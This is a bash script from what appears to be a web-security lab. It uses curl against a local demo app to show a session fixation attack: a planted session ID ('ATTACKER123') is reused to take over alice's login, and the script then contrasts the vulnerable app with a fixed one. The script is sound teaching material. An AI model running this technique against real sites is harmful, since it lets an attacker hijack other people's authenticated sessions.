#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
source ../../common/lib.sh

need curl
URL="http://localhost:5003"
rm -f victim.jar

say "4a. The attacker plants a known session ID in the victim's browser (victim.jar)"
curl -s -c victim.jar "$URL/?sessionid=ATTACKER123"
say "4b. Server's session table"
curl -s "$URL/debug/sessions"
say "4c. The victim logs in as alice, using the planted ID"
curl -s -b victim.jar -c victim.jar -L "$URL/login?user=alice"
say "4d. Session table again"
curl -s "$URL/debug/sessions"
say "4e. The attacker, in a separate 'browser', uses the same ID"
curl -s "$URL/?sessionid=ATTACKER123"

echo
echo "Vulnerable app: 4b shows ATTACKER123 not logged in, 4d shows it logged in as alice, and 4e prints 'Welcome, alice!'."
echo "Fixed app (./run.sh fixed): 4e prints 'Please log in at /login?user=alice'. The planted ID is useless."
rm -f victim.jar
